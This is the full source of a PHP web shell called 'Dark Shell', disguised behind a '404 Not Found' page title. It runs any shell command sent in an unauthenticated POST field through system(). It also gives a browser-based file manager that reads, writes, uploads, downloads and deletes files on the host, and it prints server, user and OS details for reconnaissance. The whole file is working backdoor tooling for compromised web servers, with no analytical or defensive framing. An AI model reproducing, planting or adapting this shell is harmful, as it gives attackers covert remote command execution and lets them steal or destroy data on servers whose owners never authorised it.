<?php
error_reporting(0);
set_time_limit(0);
$dir = isset($_GET['dir']) ? $_GET['dir'] : getcwd();
chdir($dir);
// Handle AJAX command execution
if (isset($_POST['ajax_cmd'])) {
    ob_start();
    system($_POST['ajax_cmd'] . " 2>&1");
    $output = ob_get_clean();
    echo $output;
    exit;
}
// Handle file operations via AJAX
if (isset($_POST['ajax_action'])) {
    $action = $_POST['ajax_action'];
    switch ($action) {
        case 'read':
            $f = $_POST['file'];
            if (file_exists($f) && is_file($f)) {
                echo htmlspecialchars(file_get_contents($f));
            }
            break;
        case 'write':
            $f = $_POST['file'];
            $c = $_POST['content'];
            file_put_contents($f, $c);
            echo "saved";
            break;
        case 'delete':
            $f = $_POST['file'];
            if (is_file($f)) unlink($f);
            else if (is_dir($f)) {
                array_map('unlink', glob("$f/*.*"));
                rmdir($f);
            }
            echo "done";
            break;
        case 'upload':
            $target = basename($_FILES['file']['name']);
            move_uploaded_file($_FILES['file']['tmp_name'], $target);
            echo "uploaded";
            break;
        case 'download':
            $f = $_POST['file'];
            if (file_exists($f)) {
                header('Content-Type: application/octet-stream');
                header('Content-Disposition: attachment; filename="'.basename($f).'"');
                readfile($f);
                exit;
            }
            break;
        case 'chdir':
            $d = $_POST['dir'];
            if (is_dir($d)) {
                chdir($d);
                echo getcwd();
            } else {
                echo "error";
            }
            break;
    }
    exit;
}
$current_dir = getcwd();
$server_info = [
    'host' => $_SERVER['SERVER_NAME'],
    'ip' => $_SERVER['SERVER_ADDR'] ?? gethostbyname($_SERVER['SERVER_NAME']),
    'software' => $_SERVER['SERVER_SOFTWARE'],
    'php_version' => phpversion(),
    'user' => function_exists('posix_getpwuid') ? posix_getpwuid(posix_geteuid())['name'] ?? 'n/a' : get_current_user(),
    'os' => PHP_OS,
    'dir' => $current_dir
];
?>
<!DOCTYPE html>
<html>
<head>
<title>404 Not Found</title>
<style>
* { margin: 0; padding: 0; box-sizing: border-box; }
body { background: #0a0a0a; color: #00ff88; font-family: 'Consolas', 'Courier New', monospace; font-size: 13px; line-height: 1.4; overflow: hidden; height: 100vh; }
.container { display: flex; flex-direction: column; height: 100vh; }
/* Header bar */
.header { background: #0d0d0d; border-bottom: 1px solid #1a3a2a; padding: 6px 12px; display: flex; align-items: center; gap: 10px; flex-shrink: 0; }
.header .prompt { color: #00cc77; }
.header .path { color: #66ffaa; flex: 1; }
.header .info { color: #338855; font-size: 11px; }
.header .info span { color: #66ffaa; }
/* Main layout */
.main { display: flex; flex: 1; overflow: hidden; }
/* File browser panel */
.file-panel { width: 280px; background: #0d0d0d; border-right: 1px solid #1a3a2a; display: flex; flex-direction: column; flex-shrink: 0; }
.file-panel .panel-header { padding: 6px 10px; border-bottom: 1px solid #1a3a2a; color: #00cc77; font-size: 11px; display: flex; justify-content: space-between; }
.file-panel .panel-header .btn { color: #338855; cursor: pointer; }
.file-panel .panel-header .btn:hover { color: #00ff88; }
.file-list { flex: 1; overflow-y: auto; padding: 0; }
.file-item { padding: 3px 10px; cursor: pointer; display: flex; align-items: center; gap: 6px; border-bottom: 1px solid #0a0a0a; }
.file-item:hover { background: #112211; }
.file-item .icon { width: 16px; text-align: center; }
.file-item .name { flex: 1; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
.file-item .size { color: #336644; font-size: 11px; }
.file-item.dir .icon { color: #ffcc44; }
.file-item.dir .name { color: #44aaff; }
.file-item.file .icon { color: #8899aa; }
.file-item.file .name { color: #ccddcc; }
.file-item.selected { background: #1a332a; }
/* Terminal panel */
.term-panel { flex: 1; display: flex; flex-direction: column; background: #0a0a0a; }
.term-output { flex: 1; overflow-y: auto; padding: 8px 12px; font-size: 13px; }
.term-output .line { white-space: pre-wrap; word-break: break-all; }
.term-output .line.error { color: #ff5544; }
.term-output .line.success { color: #00ff88; }
.term-output .line.info { color: #44aaff; }
.term-output .line.output { color: #ccddcc; }
.term-input-line { display: flex; align-items: center; padding: 4px 12px; border-top: 1px solid #1a3a2a; background: #0d0d0d; }
.term-input-line .prompt { color: #00ff88; margin-right: 8px; white-space: nowrap; }
.term-input-line .prompt .path { color: #44aaff; }
.term-input { flex: 1; background: transparent; border: none; color: #00ff88; font-family: 'Consolas', 'Courier New', monospace; font-size: 13px; outline: none; }
/* Context menu */
.context-menu { display: none; position: fixed; background: #111; border: 1px solid #1a3a2a; min-width: 140px; z-index: 100; }
.context-menu .item { padding: 6px 12px; cursor: pointer; color: #ccddcc; }
.context-menu .item:hover { background: #1a332a; color: #00ff88; }
/* Scrollbar */
::-webkit-scrollbar { width: 6px; }
::-webkit-scrollbar-track { background: #0a0a0a; }
::-webkit-scrollbar-thumb { background: #1a3a2a; }
::-webkit-scrollbar-thumb:hover { background: #2a5a3a; }
/* Modal */
.modal-overlay { display: none; position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0,0,0,0.7); z-index: 200; }
.modal { position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%); background: #111; border: 1px solid #1a3a2a; width: 600px; max-width: 90%; max-height: 80vh; z-index: 201; }
.modal-header { padding: 8px 12px; border-bottom: 1px solid #1a3a2a; display: flex; justify-content: space-between; }
.modal-header .title { color: #00cc77; }
.modal-header .close { color: #ff5544; cursor: pointer; }
.modal-body { padding: 12px; overflow-y: auto; max-height: calc(80vh - 80px); }
.modal-body textarea { width: 100%; min-height: 200px; background: #0a0a0a; border: 1px solid #1a3a2a; color: #00ff88; font-family: 'Consolas', monospace; font-size: 12px; padding: 8px; resize: vertical; }
.modal-body input[type=text] { width: 100%; background: #0a0a0a; border: 1px solid #1a3a2a; color: #00ff88; padding: 6px; font-family: 'Consolas', monospace; margin-bottom: 6px; }
.modal-footer { padding: 6px 12px; border-top: 1px solid #1a3a2a; text-align: right; }
.modal-footer button { background: #1a3a2a; border: none; color: #00ff88; padding: 4px 12px; cursor: pointer; font-family: 'Consolas', monospace; }
.modal-footer button:hover { background: #2a5a3a; }
.fade-in { animation: fadeIn 0.15s ease-in; }
@keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
</style>
</head>
<body>
<div class="container">
    <!-- Header bar -->
    <div class="header">
        <span class="prompt">⦿</span>
        <span class="path" id="headerPath"><?php echo htmlspecialchars($current_dir); ?></span>
        <span class="info"><span id="infoUser"><?php echo $server_info['user']; ?></span>@<span id="infoHost"><?php echo $server_info['host']; ?></span> | PHP <span id="infoPhp"><?php echo $server_info['php_version']; ?></span></span>
    </div>
    <div class="main">
        <!-- Left: File Browser -->
        <div class="file-panel">
            <div class="panel-header">
                <span>FILES</span>
                <span><span class="btn" onclick="navigateUp()">⬆</span> <span class="btn" onclick="refreshFiles()">↻</span></span>
            </div>
            <div class="file-list" id="fileList"></div>
        </div>
        <!-- Right: Terminal -->
        <div class="term-panel">
            <div class="term-output" id="termOutput">
                <div class="line info">[+] Dark Shell initialized</div>
                <div class="line info">[+] Server: <?php echo $server_info['host'] . ' (' . $server_info['ip'] . ')'; ?></div>
                <div class="line info">[+] OS: <?php echo $server_info['os']; ?> | PHP: <?php echo $server_info['php_version']; ?></div>
                <div class="line info">[+] User: <?php echo $server_info['user']; ?></div>
                <div class="line info">[+] Type <span style="color:#ffcc44">help</span> for available commands</div>
                <div class="line info">&nbsp;</div>
            </div>
            <div class="term-input-line">
                <span class="prompt">$ <span class="path" id="termPath"><?php echo htmlspecialchars(basename($current_dir)); ?></span>❯</span>
                <input type="text" class="term-input" id="termInput" autofocus spellcheck="false" autocomplete="off">
            </div>
        </div>
    </div>
</div>
<div class="context-menu" id="contextMenu">
    <div class="item" onclick="ctxAction('download')">Download</div>
    <div class="item" onclick="ctxAction('edit')">Edit</div>
    <div class="item" onclick="ctxAction('rename')">Rename</div>
    <div class="item" onclick="ctxAction('delete')">Delete</div>
</div>
<div class="modal-overlay" id="modalOverlay" onclick="closeModal()"></div>
<div class="modal fade-in" id="modal">
    <div class="modal-header">
        <span class="title" id="modalTitle">Edit File</span>
        <span class="close" onclick="closeModal()">✕</span>
    </div>
    <div class="modal-body" id="modalBody"></div>
    <div class="modal-footer" id="modalFooter"></div>
</div>
<script>
// ===== STATE =====
let currentDir = '<?php echo addslashes($current_dir); ?>';
let history = [];
let historyIdx = -1;
let ctxTarget = null;
// ===== INIT =====
document.addEventListener('DOMContentLoaded', function() {
    loadFiles();
    const input = document.getElementById('termInput');
    input.addEventListener('keydown', function(e) {
        if (e.key === 'Enter') {
            executeCommand(this.value);
            this.value = '';
            historyIdx = -1;
        } else if (e.key === 'ArrowUp') {
            e.preventDefault();
            if (history.length > 0) {
                historyIdx = Math.max(0, historyIdx - 1);
                this.value = history[historyIdx];
            }
        } else if (e.key === 'ArrowDown') {
            e.preventDefault();
            if (historyIdx < history.length - 1) {
                historyIdx++;
                this.value = history[historyIdx];
            } else {
                historyIdx = -1;
                this.value = '';
            }
        }
    });
    // Right-click context menu
    document.addEventListener('contextmenu', function(e) {
        const item = e.target.closest('.file-item');
        if (item) {
            e.preventDefault();
            ctxTarget = item.dataset;
            const menu = document.getElementById('contextMenu');
            menu.style.display = 'block';
            menu.style.left = e.clientX + 'px';
            menu.style.top = e.clientY + 'px';
        }
    });
    document.addEventListener('click', function() {
        document.getElementById('contextMenu').style.display = 'none';
    });
});
// ===== FILE BROWSER =====
function loadFiles(dir) {
    dir = dir || currentDir;
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.onload = function() {
        // We use hidden approach: list via system command
        fetchFiles(dir);
    };
    xhr.send('ajax_action=chdir&dir=' + encodeURIComponent(dir));
}
function fetchFiles(dir) {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.onload = function() {
        const list = document.getElementById('fileList');
        list.innerHTML = '';
        
        // Parse the directory listing
        const dirs = [];
        const files = [];
        const lines = this.responseText.split('\n');
        for (let line of lines) {
            line = line.trim();
            if (!line) continue;
            // Format: type|name|size
            const parts = line.split('|');
            if (parts.length >= 2) {
                if (parts[0] === 'dir') {
                    dirs.push({ name: parts[1], size: parts[2] || '' });
                } else {
                    files.push({ name: parts[1], size: parts[2] || '' });
                }
            }
        }
        
        // Parent directory
        const parent = document.createElement('div');
        parent.className = 'file-item dir';
        parent.innerHTML = '<span class="icon">📁</span><span class="name">..</span><span class="size"></span>';
        parent.onclick = function() { navigateUp(); };
        parent.oncontextmenu = function(e) { e.preventDefault(); };
        list.appendChild(parent);
        
        // Directories
        for (let d of dirs) {
            const el = document.createElement('div');
            el.className = 'file-item dir';
            el.dataset.name = d.name;
            el.dataset.type = 'dir';
            el.innerHTML = '<span class="icon">📁</span><span class="name">' + escapeHtml(d.name) + '</span><span class="size">' + escapeHtml(d.size) + '</span>';
            el.onclick = function() { navigateTo(this.dataset.name); };
            list.appendChild(el);
        }
        
        // Files
        for (let f of files) {
            const el = document.createElement('div');
            el.className = 'file-item file';
            el.dataset.name = f.name;
            el.dataset.type = 'file';
            el.innerHTML = '<span class="icon">📄</span><span class="name">' + escapeHtml(f.name) + '</span><span class="size">' + escapeHtml(f.size) + '</span>';
            el.onclick = function() { openFile(this.dataset.name); };
            list.appendChild(el);
        }
    };
    xhr.send('ajax_cmd=ls -la ' + escapeshellarg(dir) + ' 2>/dev/null | tail -n +2 | awk \'{if(substr($1,1,1)=="d") printf "dir|%s|\\n", $NF; else printf "file|%s|%s\\n", $NF, $5}\'');
}
function refreshFiles() {
    fetchFiles(currentDir);
}
function navigateTo(name) {
    currentDir = currentDir.replace(/\/$/, '') + '/' + name;
    document.getElementById('headerPath').textContent = currentDir;
    document.getElementById('termPath').textContent = name;
    fetchFiles(currentDir);
}
function navigateUp() {
    const parts = currentDir.replace(/\/$/, '').split('/');
    parts.pop();
    currentDir = parts.join('/') || '/';
    document.getElementById('headerPath').textContent = currentDir;
    document.getElementById('termPath').textContent = basename(currentDir);
    fetchFiles(currentDir);
}
function basename(path) {
    return path.replace(/\/$/, '').split('/').pop() || '/';
}
function escapeshellarg(str) {
    return "'" + str.replace(/'/g, "'\\''") + "'";
}
function escapeHtml(str) {
    const div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
}
// ===== TERMINAL =====
function executeCommand(cmd) {
    if (!cmd.trim()) return;
    
    history.push(cmd);
    
    const output = document.getElementById('termOutput');
    
    // Echo the command
    const cmdLine = document.createElement('div');
    cmdLine.className = 'line';
    cmdLine.innerHTML = '<span style="color:#00ff88">$</span> <span style="color:#44aaff">' + escapeHtml(basename(currentDir)) + '</span>❯ ' + escapeHtml(cmd);
    output.appendChild(cmdLine);
    
    // Built-in commands
    if (cmd === 'help') {
        addLine('output', 'Available commands:');
        addLine('output', '  help          - Show this help');
        addLine('output', '  clear         - Clear terminal');
        addLine('output', '  ls [dir]      - List directory');
        addLine('output', '  cd <dir>      - Change directory');
        addLine('output', '  cat <file>    - View file contents');
        addLine('output', '  rm <file>     - Delete file');
        addLine('output', '  mkdir <dir>   - Create directory');
        addLine('output', '  whoami        - Current user');
        addLine('output', '  id            - User identity');
        addLine('output', '  pwd           - Print working directory');
        addLine('output', '  uname -a      - System info');
        addLine('output', '  ip addr       - Network interfaces');
        addLine('output', '  ps aux        - Running processes');
        addLine('output', 'Any other command is passed directly to the shell');
        scrollBottom();
        return;
    }
    
    if (cmd === 'clear') {
        output.innerHTML = '';
        scrollBottom();
        return;
    }
    
    // Handle cd locally
    if (cmd.startsWith('cd ')) {
        const dir = cmd.substring(3).trim();
        const xhr = new XMLHttpRequest();
        xhr.open('POST', '', true);
        xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
        xhr.onload = function() {
            if (this.responseText !== 'error') {
                currentDir = this.responseText;
                document.getElementById('headerPath').textContent = currentDir;
                document.getElementById('termPath').textContent = basename(currentDir);
                fetchFiles(currentDir);
            } else {
                addLine('error', 'cd: ' + dir + ': No such directory');
                scrollBottom();
            }
        };
        xhr.send('ajax_action=chdir&dir=' + encodeURIComponent(dir));
        return;
    }
    
    // Execute via AJAX
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.onload = function() {
        const result = this.responseText.trim();
        if (result) {
            const lines = result.split('\n');
            for (let line of lines) {
                addLine('output', line);
            }
        }
        scrollBottom();
    };
    xhr.send('ajax_cmd=' + encodeURIComponent(cmd));
}
function addLine(type, text) {
    const output = document.getElementById('termOutput');
    const line = document.createElement('div');
    line.className = 'line ' + type;
    line.textContent = text;
    output.appendChild(line);
}
function scrollBottom() {
    const output = document.getElementById('termOutput');
    output.scrollTop = output.scrollHeight;
}
// ===== FILE OPERATIONS =====
function openFile(name) {
    const path = currentDir.replace(/\/$/, '') + '/' + name;
    
    // Check if it's a text file by reading it
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.onload = function() {
        const content = this.responseText;
        showEditor(name, path, content);
    };
    xhr.send('ajax_action=read&file=' + encodeURIComponent(path));
}
function showEditor(name, path, content) {
    const modal = document.getElementById('modal');
    const overlay = document.getElementById('modalOverlay');
    document.getElementById('modalTitle').textContent = 'Editing: ' + name;
    
    let body = document.getElementById('modalBody');
    body.innerHTML = '<textarea id="editorContent">' + escapeHtml(content) + '</textarea>';
    
    let footer = document.getElementById('modalFooter');
    footer.innerHTML = '<button onclick="saveFile(\'' + escapeHtml(path) + '\')">Save</button>';
    
    modal.style.display = 'block';
    overlay.style.display = 'block';
}
function saveFile(path) {
    const content = document.getElementById('editorContent').value;
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.onload = function() {
        closeModal();
        document.getElementById('termOutput').innerHTML += '<div class="line success">[+] File saved: ' + escapeHtml(path) + '</div>';
        scrollBottom();
    };
    xhr.send('ajax_action=write&file=' + encodeURIComponent(path) + '&content=' + encodeURIComponent(content));
}
function closeModal() {
    document.getElementById('modal').style.display = 'none';
    document.getElementById('modalOverlay').style.display = 'none';
}
function ctxAction(action) {
    document.getElementById('contextMenu').style.display = 'none';
    if (!ctxTarget) return;
    
    const name = ctxTarget.name;
    const path = currentDir.replace(/\/$/, '') + '/' + name;
    
    switch(action) {
        case 'download':
            const a = document.createElement('a');
            a.href = '?download=' + encodeURIComponent(path);
            a.download = name;
            a.click();
            break;
        case 'edit':
            openFile(name);
            break;
        case 'rename':
            const newName = prompt('Rename to:', name);
            if (newName && newName !== name) {
                const xhr = new XMLHttpRequest();
                xhr.open('POST', '', true);
                xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
                xhr.onload = function() { refreshFiles(); };
                xhr.send('ajax_cmd=mv ' + escapeshellarg(path) + ' ' + escapeshellarg(currentDir + '/' + newName));
            }
            break;
        case 'delete':
            if (confirm('Delete ' + name + '?')) {
                const xhr = new XMLHttpRequest();
                xhr.open('POST', '', true);
                xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
                xhr.onload = function() { refreshFiles(); };
                xhr.send('ajax_action=delete&file=' + encodeURIComponent(path));
            }
            break;
    }
}
// ===== KEYBOARD SHORTCUTS =====
document.addEventListener('keydown', function(e) {
    // Ctrl+L = clear terminal
    if (e.ctrlKey && e.key === 'l') {
        e.preventDefault();
        document.getElementById('termOutput').innerHTML = '';
    }
    // Ctrl+R = refresh files
    if (e.ctrlKey && e.key === 'r') {
        e.preventDefault();
        refreshFiles();
    }
});
// Focus input when clicking terminal
document.querySelector('.term-panel').addEventListener('click', function() {
    document.getElementById('termInput').focus();
});
// Also handle download via URL
const urlParams = new URLSearchParams(window.location.search);
if (urlParams.has('download')) {
    const filePath = urlParams.get('download');
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.responseType = 'blob';
    xhr.onload = function() {
        const a = document.createElement('a');
        a.href = URL.createObjectURL(this.response);
        a.download = filePath.split('/').pop();
        a.click();
    };
    xhr.send('ajax_action=download&file=' + encodeURIComponent(filePath));
}
</script>
</body>
</html>
